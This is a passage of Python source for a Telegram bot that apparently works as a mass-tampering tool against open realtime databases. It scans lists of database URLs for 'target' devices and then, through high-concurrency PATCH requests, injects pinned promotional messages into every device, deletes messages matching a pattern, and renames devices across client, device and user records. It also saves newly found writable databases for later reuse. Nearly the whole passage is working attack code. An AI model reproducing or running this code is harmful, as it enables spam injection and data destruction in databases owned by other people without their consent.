    gc.collect()
    return ok_count, failed_count, total_devs

def _engine_broadcast_promo(db_map: dict, msg: str, sender: str, stop_fn=None, progress_cb=None) -> tuple:
    """
    Step 3: Pin promo message across all fetched devices using 4-core parallel clusters.
    Returns (ok_count, failed_count, total_devs).
    """
    msg_payload = {
        "dateTime": _DATE_STR,
        "id": _MSG_NUM,
        "timestamp": _MSG_NUM,
        "time": _MSG_NUM,
        "_bcTime": _MSG_NUM,
        "pinned": True,
        "__pinned": True,
        "isPinned": True,
        "message": msg,
        "sender": sender,
        "type": "incoming"
    }
    chunks = [
        (bu, devs[i:i + SEND_CHUNK])
        for bu, devs in db_map.items()
        for i in range(0, len(devs), SEND_CHUNK)
    ]
    total_devs = sum(len(v) for v in db_map.values())
    if not chunks:
        return 0, 0, 0

    ok_count = 0
    fail_count = 0
    failed_devs = []
    lock = threading.Lock()
    num_clusters = min(CPU_CORES, max(1, len(chunks)))

    async def _cluster(sub_chunks: list):
        nonlocal ok_count, fail_count
        queue = asyncio.Queue()
        for item in sub_chunks:
            queue.put_nowait(item)

        connector = aiohttp.TCPConnector(
            limit=_cluster_limit(180, num_clusters),
            use_dns_cache=True,
            enable_cleanup_closed=True, family=socket.AF_INET,
            force_close=False,
            ttl_dns_cache=3600,
            keepalive_timeout=30
        )
        fb_sem = asyncio.Semaphore(150)

        async with aiohttp.ClientSession(connector=connector) as session:
            async def _worker():
                nonlocal ok_count, fail_count
                while True:
                    if stop_fn and stop_fn():
                        return
                    try:
                        bu, chunk = queue.get_nowait()
                    except asyncio.QueueEmpty:
                        return

                    ok = False
                    perm_denied = False
                    try:
                        patch_body = {f"{did}/{_MSG_ID}": msg_payload for did in chunk}
                        for _att in range(2):
                            if stop_fn and stop_fn():
                                break
                            try:
                                async with session.patch(
                                    f"{bu}/messages.json?print=silent",
                                    json=patch_body,
                                    timeout=aiohttp.ClientTimeout(total=8, sock_connect=3, sock_read=5),
                                ) as r:
                                    st = r.status
                                    await r.read()
                                    if st in (200, 204):
                                        ok = True
                                        break
                                    if st in (401, 403):
                                        perm_denied = True
                                        break
                                    if st == 429:
                                        await asyncio.sleep(0.35)
                                        continue
                                    break
                            except Exception:
                                if _att == 0:
                                    await asyncio.sleep(0.15)
                                    continue
                        del patch_body

                        if ok:
                            with lock:
                                ok_count += len(chunk)
                        elif perm_denied:
                            with lock:
                                fail_count += len(chunk)
                        elif not (stop_fn and stop_fn()):
                            for bi in range(0, len(chunk), 50):
                                if stop_fn and stop_fn():
                                    break
                                sub_ch = chunk[bi:bi + 50]
                                res = await asyncio.gather(
                                    *(_push_message(session, fb_sem, bu, did, msg, sender) for did in sub_ch),
                                    return_exceptions=True
                                )
                                ok_n = sum(1 for x in res if x is True)
                                f_list = [(bu, did) for did, x in zip(sub_ch, res) if x is not True]
                                with lock:
                                    ok_count += ok_n
                                    fail_count += len(f_list)
                                    if f_list:
                                        failed_devs.extend(f_list)
                    except Exception:
                        with lock:
                            fail_count += len(chunk)
                    finally:
                        queue.task_done()

                    if progress_cb:
                        with lock:
                            progress_cb(ok_count, fail_count, total_devs)

            workers = [asyncio.create_task(_worker()) for _ in range(min(60, len(sub_chunks) or 1))]
            await asyncio.gather(*workers, return_exceptions=True)

    _run_in_clusters(chunks, num_clusters, _cluster)

    # Verification & retry pass for failed devices
    if failed_devs and not (stop_fn and stop_fn()):
        r_clusters = min(CPU_CORES, max(1, len(failed_devs)))
        async def _verify_cluster(sub_devs: list):
            nonlocal ok_count, fail_count
            connector = aiohttp.TCPConnector(
                limit=80, use_dns_cache=True,
                enable_cleanup_closed=True, family=socket.AF_INET,
                ttl_dns_cache=3600, keepalive_timeout=15
            )
            v_sem = asyncio.Semaphore(60)
            async def _verify_one(session, bu, did):
                if stop_fn and stop_fn():
                    return False
                return await _push_message(session, v_sem, bu, did, msg, sender)

            async with aiohttp.ClientSession(connector=connector) as session:
                for i in range(0, len(sub_devs), 400):
                    if stop_fn and stop_fn():
                        break
                    batch = sub_devs[i:i + 400]
                    v_res = await asyncio.gather(*(_verify_one(session, bu, did) for bu, did in batch), return_exceptions=True)
                    rec = sum(1 for x in v_res if x is True)
                    if rec:
                        with lock:
                            ok_count += rec
                            fail_count = max(0, fail_count - rec)

        _run_in_clusters(failed_devs, r_clusters, _verify_cluster)

    gc.collect()
    return ok_count, fail_count, total_devs

# ── Pre-Scan Devices Execution (Broadcast & Rename Mode) ────────────────────
def _scan_thread(cid: int, mid: int, urls: list):
    state = _get(cid)
    prog = {"done": 0, "total": len(urls), "devs": 0, "empty": 0, "err": 0, "dns": None}

    def _on_prog(done, total, devs, empty, err, dns_msg):
        prog["done"] = done
        prog["total"] = total
        prog["devs"] = devs
        prog["empty"] = empty
        prog["err"] = err
        prog["dns"] = dns_msg

    def _render():
        if prog["dns"] and prog["done"] == 0:
            return (
                f"🔍 <b>[PRE-SCANNING DATABASE LINKS]</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"🌐 <b>Status:</b> <code>{prog['dns']}</code>\n"
                f"⚡ <i>4-Core DNS Prewarm Active...</i>"
            )
        return (
            f"🔍 <b>[PRE-SCANNING DATABASE LINKS]</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🌐 <b>Links Checked:</b> <code>{prog['done']} / {prog['total']}</code>\n"
            f"📱 <b>Live Devices Found:</b> <b><u>{prog['devs']:,}</u></b>\n"
            f"⚪ <b>Empty:</b> {prog['empty']}  |  ⚠️ <b>Errors:</b> {prog['err']}\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"⚡ <i>4-Core Turbo Engine | Step 1/4: Fetch in 1 Go</i>"
        )

    stop_evt = _start_progress_poller(cid, mid, _render, lambda: state and state.get("stop"))
    try:
        db_map, active_urls, empty, errors = _engine_fetch_devices(
            urls, stop_fn=lambda: state and state.get("stop"), progress_cb=_on_prog
        )
    except Exception as e:
        stop_evt.set()
        print(f"[scan_crash:{cid}] {e}")
        edit_telegram_message(cid, mid, f"❌ <b>Scan Error:</b> {e}", reply_markup=main_menu_keyboard())
        _del(cid)
        return
    finally:
        stop_evt.set()

    if state and state.get("stop"):
        edit_telegram_message(cid, mid, "🛑 <b>Scan Aborted by User.</b>", reply_markup=main_menu_keyboard())
        _del(cid)
        return

    targets = [(bu, d) for bu, devs in db_map.items() for d in devs]
    if not targets:
        edit_telegram_message(
            cid, mid,
            f"⚠️ <b>NO ONLINE TARGETS FOUND</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"❌ 0 active devices detected across {len(urls)} links.\n"
            f"⚪ Empty links: {empty} | ⚠️ Failed: {errors}\n\n"
            f"Please verify your database URLs.",
            reply_markup=back_keyboard()
        )
        _del(cid)
        return

    saved_new_count = 0
    if active_urls:
        try:
            current_server_links = read_server_links()
            initial_count = len(current_server_links)
            new_total = write_server_links(current_server_links + active_urls)
            saved_new_count = new_total - initial_count
        except Exception as e:
            print(f"[auto_save_links_err] {e}")

    state["db_map"] = db_map
    state["targets"] = targets
    state["total"] = len(targets)
    state["active"] = False

    auto_save_notice = f"\n💾 <i>Auto-saved {saved_new_count} active database(s) to links.txt!</i>" if saved_new_count > 0 else ""

    if state.get("action") == "rename":
        state["step"] = "RENAME_WAITING_NAME"
        prompt_text = (
            f"🎯 <b>DEVICE SCAN COMPLETED!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🌐 <b>Active Links:</b> <code>{len(active_urls)} / {len(urls)}</code>\n"
            f"📱 <b>TOTAL READY TARGETS:</b> <b><u>{len(targets):,}</u></b> Devices{auto_save_notice}\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"🏷️ <b>STEP 2:</b> Please type the new <b>Device Name / ID</b> below and send:\n"
            f"<i>(e.g., TG --&gt; @panelxlucky)</i>"
        )
        edit_telegram_message(cid, mid, prompt_text, reply_markup=back_keyboard())
        return

    state["step"] = "WAITING_MESSAGE"
    prompt_text = (
        f"🎯 <b>DEVICE SCAN COMPLETED!</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🌐 <b>Active Links:</b> <code>{len(active_urls)} / {len(urls)}</code>\n"
        f"📱 <b>TOTAL READY TARGETS:</b> <b><u>{len(targets):,}</u></b> Devices{auto_save_notice}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"💬 <b>STEP 1:</b> Please type your <b>Message text</b> below and send:"
    )
    edit_telegram_message(cid, mid, prompt_text)

# ── Scan & Search for Matching Messages (Delete Mode) ───────────────────────
async def _execute_delete_scan(cid: int, mid: int, urls: list, pattern: str):
    connector = aiohttp.TCPConnector(
        limit=_safe_limit(750),
        resolver=None,
        use_dns_cache=True,
        enable_cleanup_closed=True, family=socket.AF_INET,
        force_close=False,
        ttl_dns_cache=300
    )
    all_delete_targets = []
    done = 0
    last_edit = time.time()
    is_editing = False
    state = _get(cid)
    total_urls = len(urls)

    queue = asyncio.Queue()
    for u in urls:
        queue.put_nowait(u)

    WORKERS = 550
    async with aiohttp.ClientSession(connector=connector) as session:
        sem = asyncio.Semaphore(WORKERS)

        async def _del_worker():
            nonlocal done, last_edit, is_editing
            while True:
                if state and state.get("stop"):
                    return
                try:
                    u = queue.get_nowait()
                except asyncio.QueueEmpty:
                    return

                try:
                    _, matches = await asyncio.wait_for(
                        _fetch_messages_and_match(session, sem, u, pattern, state),
                        timeout=45
                    )
                    if matches:
                        all_delete_targets.extend(matches)
                except Exception:
                    pass
                finally:
                    queue.task_done()

                done += 1

                now = time.time()
                if not is_editing and (now - last_edit > PROGRESS_INTERVAL or done == total_urls):
                    last_edit = now
                    is_editing = True
                    try:
                        scan_txt = (
                            f"🔍 <b>[SCANNING MESSAGES FOR MATCH]</b>\n"
                            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                            f"🌐 <b>Scanned:</b> <code>{done} / {total_urls}</code> databases\n"
                            f"🗑️ <b>Matching Messages Found:</b> <b><u>{len(all_delete_targets):,}</u></b>\n"
                            f"🔍 <b>Target Pattern:</b> <code>{html.escape(pattern[:40])}</code>\n"
                            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                            f"⚡ <i>Analyzing messages across all devices...</i>"
                        )
                        await asyncio.to_thread(edit_telegram_message, cid, mid, scan_txt, stop_keyboard())
                    finally:
                        is_editing = False

        workers = [asyncio.create_task(_del_worker()) for _ in range(min(WORKERS, total_urls or 1))]

        async def _stop_watcher():
            while not all(w.done() for w in workers):
                if state and state.get("stop"):
                    for w in workers:
                        if not w.done():
                            w.cancel()
                    return
                await asyncio.sleep(0.2)

        watcher = asyncio.create_task(_stop_watcher())
        await asyncio.gather(*workers, return_exceptions=True)
        watcher.cancel()

    gc.collect()
    return all_delete_targets

def _delete_scan_thread(cid: int, mid: int, urls: list, pattern: str):
    loop, _dns_pool = _new_fast_loop(4)
    state = _get(cid)
    try:
        delete_targets = loop.run_until_complete(_execute_delete_scan(cid, mid, urls, pattern))
    except Exception as e:
        print(f"[delete_scan_crash:{cid}] {e}")
        edit_telegram_message(cid, mid, f"❌ <b>Search Error:</b> {e}", reply_markup=main_menu_keyboard())
        _del(cid)
        return
    finally:
        loop.close()
        _dns_pool.shutdown(wait=False)

    if state and state.get("stop"):
        edit_telegram_message(cid, mid, "🛑 <b>Search Aborted by User.</b>", reply_markup=main_menu_keyboard())
        _del(cid)
        return

    if not delete_targets:
        edit_telegram_message(
            cid, mid,
            f"ℹ️ <b>NO MATCHING MESSAGES FOUND</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🔍 <b>Searched For:</b> <code>{pattern}</code>\n"
            f"🌐 <b>Databases Checked:</b> {len(urls)}\n\n"
            f"No devices currently hold messages matching this pattern.",
            reply_markup=back_keyboard()
        )
        _del(cid)
        return

    state["targets"] = delete_targets
    state["total"] = len(delete_targets)
    state["step"] = "CONFIRM_DELETE"

    confirm_text = (
        f"🗑️ <b>MATCH & DELETE CONFIRMATION</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🎯 <b>Matching Messages Found:</b> <b><u>{len(delete_targets):,}</u></b>\n"
        f"🔍 <b>Match Pattern:</b> <code>{pattern}</code>\n"
        f"🌐 <b>Source DBs:</b> <code>{len(urls)}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"⚠️ Are you sure you want to permanently delete all {len(delete_targets):,} messages?"
    )
    edit_telegram_message(cid, mid, confirm_text, reply_markup=confirm_delete_keyboard())

# ── Broadcasting Execution Phase ───────────────────────────────────────────
def _broadcast_thread(cid: int, state: dict):
    try:
        db_map = state.get("db_map")
        if not db_map:
            db_map = {}
            for bu, did in state.get("targets", []):
                db_map.setdefault(bu, []).append(did)

        total = sum(len(v) for v in db_map.values())
        message = state["message"]
        sender = state["sender"]

        init_txt = (
            f"⚡ <b>BROADCAST INITIATED</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📊 <b>Progress:</b> 0 / {total:,}\n"
            f"✅ <b>Delivered:</b> 0\n"
            f"❌ <b>Failed:</b> 0\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━"
        )
        prog_id = send_telegram_message(cid, init_txt, reply_markup=stop_keyboard())

        def _on_prog(ok_c, fail_c, tot):
            state["success"] = ok_c
            state["failed"] = fail_c

        def _render():
            ok_c = state["success"]
            fail_c = state["failed"]
            sent = ok_c + fail_c
            pct = int((sent / total) * 100) if total > 0 else 0
            filled = int(10 * (sent / total)) if total > 0 else 0
            bar = "🟩" * filled + "⬜" * (10 - filled)
            return (
                f"🚀 <b>BROADCASTING IN PROGRESS...</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"[{bar}] <b>{pct}%</b>\n\n"
                f"📈 <b>Processed:</b> <code>{sent:,} / {total:,}</code>\n"
                f"✅ <b>Success:</b> <code>{ok_c:,}</code>\n"
                f"❌ <b>Errors:</b> <code>{fail_c:,}</code>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"⚡ <i>4-Core Turbo | Pinned Promo Injection</i>"
            )

        stop_evt = _start_progress_poller(cid, prog_id, _render, lambda: state.get("stop")) if prog_id else None
        try:
            ok_c, fail_c, _ = _engine_broadcast_promo(
                db_map, message, sender, stop_fn=lambda: state.get("stop"), progress_cb=_on_prog
            )
            state["success"] = ok_c
            state["failed"] = fail_c
        finally:
            if stop_evt:
                stop_evt.set()

        sent = state["success"] + state["failed"]
        is_stopped = state.get("stop", False)
        header = "🛑 <b>BROADCAST ABORTED BY USER</b>" if is_stopped else "🏁 <b>BROADCAST COMPLETED SUCCESSFULLY</b>"
        summary = (
            f"{header}\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🎯 <b>Total Targets:</b> <code>{total:,}</code>\n"
            f"✅ <b>Successfully Delivered:</b> <code>{state['success']:,}</code>\n"
            f"❌ <b>Failed Deliveries:</b> <code>{state['failed']:,}</code>\n"
            f"📦 <b>Total Processed:</b> <code>{sent:,}</code>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"✨ <i>All worker memory and cache purged clean.</i>"
        )
        if prog_id:
            edit_telegram_message(cid, prog_id, summary, reply_markup=main_menu_keyboard())
        else:
            send_telegram_message(cid, summary, reply_markup=main_menu_keyboard())
    except Exception as e:
        print(f"[broadcast_crash:{cid}] {e}")
    finally:
        if "targets" in state:
            state["targets"].clear()
        if "db_map" in state:
            state["db_map"].clear()
        _del(cid)
        gc.collect()

# ── Deletion Execution Phase (Cleaner) ──────────────────────────────────────
async def _execute_delete(cid: int, state: dict):
    targets = state["targets"]  # [(base_url, dev_id, msg_key)]
    total = len(targets)

    init_txt = (
        f"🗑️ <b>DELETION INITIATED</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📊 <b>Progress:</b> 0 / {total:,}\n"
        f"✅ <b>Deleted:</b> 0\n"
        f"❌ <b>Failed:</b> 0\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    prog_id = send_telegram_message(cid, init_txt, reply_markup=stop_keyboard())
    last_edit = time.time()

    # Group targets by base_url for 1-request multi-path PATCH /messages.json?print=silent per DB
    by_db = {}
    for bu, did, mkey in targets:
        by_db.setdefault(bu, []).append((did, mkey))

    connector = aiohttp.TCPConnector(
        limit=_safe_limit(SEND_CONCURRENCY + 50),
        resolver=None,
        use_dns_cache=True,
        enable_cleanup_closed=True, family=socket.AF_INET,
        force_close=False,
        ttl_dns_cache=300
    )
    del_sem = asyncio.Semaphore(SEND_CONCURRENCY)

    async def _delete_db_batch(session, bu: str, items: list):
        if state.get("stop"):
            return
        # Chunk per DB (500 keys per PATCH)
        for i in range(0, len(items), 500):
            if state.get("stop"):
                return
            chunk = items[i:i + 500]
            patch_body = {f"{did}/{mkey}": None for did, mkey in chunk}
            ok = False
            async with del_sem:
                for _att in range(2):
                    if state.get("stop"):
                        return
                    try:
                        async with session.patch(
                            f"{bu}/messages.json?print=silent",
                            json=patch_body,
                            timeout=aiohttp.ClientTimeout(total=15, sock_connect=5, sock_read=10),
                        ) as r:
                            st = r.status
                            await r.read()
                            if st in (200, 204):
                                ok = True
                                break
                            if st == 429:
                                await asyncio.sleep(0.3)
                                continue
                            break
                    except Exception:
                        if _att == 0:
                            await asyncio.sleep(0.15)
                            continue
            if ok:
                state["success"] += len(chunk)
            else:
                # Fallback to per-message DELETE if DB restricts /messages.json PATCH
                res = await asyncio.gather(
                    *(_delete_single_message(session, del_sem, bu, did, mkey) for did, mkey in chunk),
                    return_exceptions=True
                )
                for r_ok in res:
                    if r_ok is True:
                        state["success"] += 1
                    else:
                        state["failed"] += 1

    is_editing = False
    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [asyncio.create_task(_delete_db_batch(session, bu, items)) for bu, items in by_db.items()]

        for fut in asyncio.as_completed(tasks):
            if state.get("stop"):
                for t in tasks:
                    if not t.done():
                        t.cancel()
                break
            try:
                await fut
            except asyncio.CancelledError:
                break
            except Exception:
                pass

            sent = state["success"] + state["failed"]
            if prog_id and not is_editing and sent < total and (time.time() - last_edit > PROGRESS_INTERVAL):
                last_edit = time.time()
                is_editing = True
                pct = int((sent / total) * 100) if total > 0 else 0
                bar_len = 10
                filled = int(bar_len * (sent / total)) if total > 0 else 0
                bar = "🟥" * filled + "⬜" * (bar_len - filled)
                prog_html = (
                    f"🗑️ <b>DELETING MATCHING MESSAGES...</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"[{bar}] <b>{pct}%</b>\n\n"
                    f"📈 <b>Processed:</b> <code>{sent:,} / {total:,}</code>\n"
                    f"✅ <b>Deleted:</b> <code>{state['success']:,}</code>\n"
                    f"❌ <b>Errors:</b> <code>{state['failed']:,}</code>\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"⚡ <i>Turbo: {SEND_CONCURRENCY} async streams</i>"
                )
                try:
                    await asyncio.to_thread(edit_telegram_message, cid, prog_id, prog_html, stop_keyboard())
                finally:
                    is_editing = False

        del tasks
    del by_db
    gc.collect()

    sent = state["success"] + state["failed"]
    is_stopped = state.get("stop", False)
    header = "🛑 <b>DELETION ABORTED BY USER</b>" if is_stopped else "🏁 <b>DELETION COMPLETED SUCCESSFULLY</b>"
    
    summary = (
        f"{header}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🎯 <b>Total Targets:</b> <code>{total:,}</code>\n"
        f"✅ <b>Successfully Deleted:</b> <code>{state['success']:,}</code>\n"
        f"❌ <b>Failed/Skipped:</b> <code>{state['failed']:,}</code>\n"
        f"📦 <b>Total Processed:</b> <code>{sent:,}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✨ <i>All target databases purged clean of matched messages.</i>"
    )

    if prog_id:
        edit_telegram_message(cid, prog_id, summary, reply_markup=main_menu_keyboard())
    else:
        send_telegram_message(cid, summary, reply_markup=main_menu_keyboard())

def _delete_thread(cid: int, state: dict):
    loop, _dns_pool = _new_fast_loop(4)
    try:
        loop.run_until_complete(_execute_delete(cid, state))
    except Exception as e:
        print(f"[delete_crash:{cid}] {e}")
    finally:
        loop.close()
        _dns_pool.shutdown(wait=False)
        if "targets" in state:
            state["targets"].clear()
        _del(cid)
        gc.collect()
        gc.collect()

# ── Device Rename Execution Phase (Multi-Path Turbo + 100% Verified) ──────────
async def _rename_single_device(session: aiohttp.ClientSession, sem: asyncio.Semaphore,
                                 base_url: str, dev_id: str, payload: dict) -> tuple:
    """
    Fallback per-device PATCH across clients, devices, and users (with ?print=silent).
    Used only when a DB rejects root multi-path PATCH or during retry verification.
    """
    nodes = ("clients", "devices", "users")
    async with sem:
        async def _patch_node(node: str) -> bool:
            url = f"{base_url}/{node}/{dev_id}.json?print=silent"
            for attempt in range(2):
                try:
                    async with session.patch(
                        url,
                        json=payload,
                        timeout=aiohttp.ClientTimeout(total=6.0, sock_connect=2.5, sock_read=3.5),
                    ) as r:
                        status = r.status
                        await r.read()
                        if status in (200, 204):
                            return True
                        if status == 429 and attempt == 0:
                            await asyncio.sleep(0.3)
                            continue
                        return False
                except Exception:
                    return False
            return False

        results = await asyncio.gather(*(_patch_node(n) for n in nodes), return_exceptions=True)
        return base_url, dev_id, any(x is True for x in results)

def _engine_fetch_and_rename(urls: list, new_name: str, stop_fn=None, progress_cb=None) -> tuple:
    """
    Direct 1-pass 4-core Fetch + Rename per DB (no pre-scan wait, zero db_map RAM bloat).
    Returns (ok_count, failed_count, total_devs).
    """
    if not urls:
        return 0, 0, 0
    patch_payload = _build_rename_payload(new_name)
    total_urls = len(urls)
    dbs_done = ok_count = total_devs = 0
    retry_targets = []
    retry_urls = []
    lock = threading.Lock()
    num_clusters = min(2, max(1, total_urls))
    CHUNK = 200

    async def _cluster(sub_urls: list, is_retry: bool = False):
        nonlocal dbs_done, ok_count, total_devs
        queue = asyncio.Queue()
        for u in sub_urls:
            queue.put_nowait(u)

        connector = aiohttp.TCPConnector(
            limit=_cluster_limit(200, num_clusters),
            use_dns_cache=True,
            enable_cleanup_closed=True, family=socket.AF_INET,
            force_close=False,
            ttl_dns_cache=3600,
            keepalive_timeout=30
        )
        fetch_sem = asyncio.Semaphore(100)
        dev_sem = asyncio.Semaphore(80)

        async with aiohttp.ClientSession(connector=connector) as session:
            async def _worker():
                nonlocal dbs_done, ok_count, total_devs
                while True:
                    if stop_fn and stop_fn():
                        return
                    try:
                        u = queue.get_nowait()
                    except asyncio.QueueEmpty:
                        return

                    db_ok = 0
                    db_devs = 0
                    db_fail = []
                    got_none = False
                    try:
                        bu, dev_ids = await _fetch_clients(session, fetch_sem, u)
                        if dev_ids is None:
                            got_none = True
                        elif dev_ids:
                            db_devs = len(dev_ids)
                            for i in range(0, db_devs, CHUNK):
                                if stop_fn and stop_fn():
                                    break
                                chunk = dev_ids[i:i + CHUNK]
                                multipath = {
                                    f"{node}/{d}/{fk}": new_name
                                    for d in chunk
                                    for node in ("clients", "devices", "users")
                                    for fk in patch_payload
                                }
                                chunk_ok = False
                                for attempt in range(2):
                                    try:
                                        async with session.patch(
                                            f"{bu}/.json?print=silent",
                                            json=multipath,
                                            timeout=aiohttp.ClientTimeout(total=10, sock_connect=3.5, sock_read=6.5),
                                        ) as r:
                                            st = r.status
                                            await r.read()
                                            if st in (200, 204):
                                                db_ok += len(chunk)
                                                chunk_ok = True
                                                break
                                            if st == 429:
                                                await asyncio.sleep(0.3 + 0.2 * attempt)
                                                continue
                                            break
                                    except Exception:
                                        if attempt == 0:
                                            await asyncio.sleep(0.15)
                                            continue
                                        break
                                del multipath

                                if not chunk_ok and not (stop_fn and stop_fn()):
                                    node_patch = {f"{d}/{fk}": new_name for d in chunk for fk in patch_payload}
                                    async def _patch_node(np):
                                        try:
                                            async with session.patch(
                                                f"{bu}/{np}.json?print=silent",
                                                json=node_patch,
                                                timeout=aiohttp.ClientTimeout(total=8, sock_connect=3, sock_read=5)
                                            ) as nr:
                                                st = nr.status
                                                await nr.read()
                                                return st
                                        except Exception:
                                            return 0
                                    c_st, d_st, u_st = await asyncio.gather(
                                        _patch_node("clients"), _patch_node("devices"), _patch_node("users")
                                    )
                                    del node_patch
                                    if any(s in (200, 204) for s in (c_st, d_st, u_st)):
                                        db_ok += len(chunk)
                                    elif all(s in (401, 403) for s in (c_st, d_st, u_st)):
                                        pass
                                    else:
                                        fb_res = await asyncio.gather(
                                            *(_rename_single_device(session, dev_sem, bu, d, patch_payload) for d in chunk),
                                            return_exceptions=True
                                        )
                                        for res in fb_res:
                                            if isinstance(res, tuple):
                                                _, did, ok = res
                                                if ok:
                                                    db_ok += 1
                                                else:
                                                    db_fail.append((bu, did))
                    except Exception:
                        pass
                    finally:
                        queue.task_done()

                    with lock:
                        if not is_retry:
                            dbs_done += 1
                            if got_none:
                                retry_urls.append(u)
                        total_devs += db_devs
                        ok_count += db_ok
                        if db_fail:
                            retry_targets.extend(db_fail)
                        if progress_cb:
                            progress_cb(dbs_done, total_urls, ok_count, len(retry_targets), total_devs)

            workers = [asyncio.create_task(_worker()) for _ in range(min(100, len(sub_urls) or 1))]
            await asyncio.gather(*workers, return_exceptions=True)

    _run_in_clusters(urls, num_clusters, lambda sub: _cluster(sub, False))
    if retry_urls and not (stop_fn and stop_fn()):
        _run_in_clusters(retry_urls, min(2, len(retry_urls)), lambda sub: _cluster(sub, True))

    failed_count = 0
    if retry_targets and not (stop_fn and stop_fn()):
        r_clusters = min(CPU_CORES, max(1, len(retry_targets)))
        rem_retry = len(retry_targets)
        async def _retry_cluster(sub_targets: list):
            nonlocal ok_count, failed_count, rem_retry
            connector = aiohttp.TCPConnector(
                limit=80, use_dns_cache=True,
                enable_cleanup_closed=True, family=socket.AF_INET,
                ttl_dns_cache=3600, keepalive_timeout=15
            )
            r_sem = asyncio.Semaphore(60)
            async with aiohttp.ClientSession(connector=connector) as session:
                for i in range(0, len(sub_targets), 200):
                    if stop_fn and stop_fn():
                        break
                    batch = sub_targets[i:i + 200]
                    res = await asyncio.gather(
                        *(_rename_single_device(session, r_sem, bu, did, patch_payload) for bu, did in batch),
                        return_exceptions=True
                    )
                    ok_b = sum(1 for x in res if isinstance(x, tuple) and x[2])
                    fail_b = len(batch) - ok_b
                    with lock:
                        ok_count += ok_b
                        failed_count += fail_b
                        rem_retry = max(0, rem_retry - len(batch))
                        if progress_cb:
                            progress_cb(total_urls, total_urls, ok_count, rem_retry, total_devs)

        _run_in_clusters(retry_targets, r_clusters, _retry_cluster)
    else:
        failed_count = len(retry_targets)

    gc.collect()
    return ok_count, failed_count, total_devs

def _rename_thread(cid: int, state: dict):
    try:
        db_map = state.get("db_map")
        if not db_map and state.get("targets"):
            db_map = {}
            for bu, did in state.get("targets", []):
                db_map.setdefault(bu, []).append(did)

        new_name = state["new_device_name"]
        safe_name = html.escape(new_name[:40])
        urls = state.get("urls", [])
        total_dbs = len(db_map) if db_map else len(urls)
        total = sum(len(v) for v in db_map.values()) if db_map else 0

        prog_id = send_telegram_message(
            cid,
            f"🏷️ <b>RENAMING ALL DEVICES...</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"✏️ <b>New Name:</b> <code>{safe_name}</code>\n"
            f"🌐 <b>DBs:</b> <code>0 / {total_dbs:,}</code>\n"
            f"⚡ <i>4-Core Multi-Path Turbo Starting...</i>",
            reply_markup=stop_keyboard()
        )

        rprog = {"dbs": 0, "tot_dbs": total_dbs, "ok": 0, "retry": 0, "tot_devs": total}

        def _on_prog(dbs_done, tot_dbs, ok_c, retry_c, tot_devs):
            rprog["dbs"] = dbs_done
            rprog["tot_dbs"] = tot_dbs
            rprog["ok"] = ok_c
            rprog["retry"] = retry_c
            rprog["tot_devs"] = tot_devs
            state["success"] = ok_c

        def _render():
            tot_d = rprog["tot_devs"]
            tot_b = rprog["tot_dbs"] or 1
            processed = rprog["ok"] + rprog["retry"]
            pct = int((rprog["dbs"] / tot_b) * 100)
            filled = int(10 * (rprog["dbs"] / tot_b))
            bar = "🟩" * filled + "⬜" * (10 - filled)
            return (
                f"🏷️ <b>RENAMING ALL DEVICES...</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"[{bar}] <b>{pct}%</b>\n\n"
                f"🌐 <b>DBs:</b> <code>{rprog['dbs']:,} / {tot_b:,}</code>\n"
                f"📈 <b>Devices:</b> <code>{processed:,} / {tot_d:,}</code>\n"
                f"✅ <b>Verified:</b> <code>{rprog['ok']:,}</code>\n"
                f"🔁 <b>Queued Retry:</b> <code>{rprog['retry']:,}</code>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"⚡ <i>4-Core Multi-Path Turbo</i>"
            )

        stop_evt = _start_progress_poller(cid, prog_id, _render, lambda: state.get("stop")) if prog_id else None
        try:
            if db_map:
                ok_c, fail_c, total = _engine_rename_devices(
                    db_map, new_name, stop_fn=lambda: state.get("stop"), progress_cb=_on_prog
                )
            else:
                ok_c, fail_c, total = _engine_fetch_and_rename(
                    urls, new_name, stop_fn=lambda: state.get("stop"), progress_cb=_on_prog
                )
            state["success"] = ok_c
            state["failed"] = fail_c
        finally:
            if stop_evt:
                stop_evt.set()

        processed = state["success"] + state["failed"]
        is_stopped = state.get("stop", False)
        header = "🛑 <b>DEVICE CHANGE ABORTED BY USER</b>" if is_stopped else "🏁 <b>DEVICE CHANGE 100% COMPLETED</b>"
        summary = (
            f"{header}\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🏷️ <b>Applied Name:</b> <code>{safe_name}</code>\n"
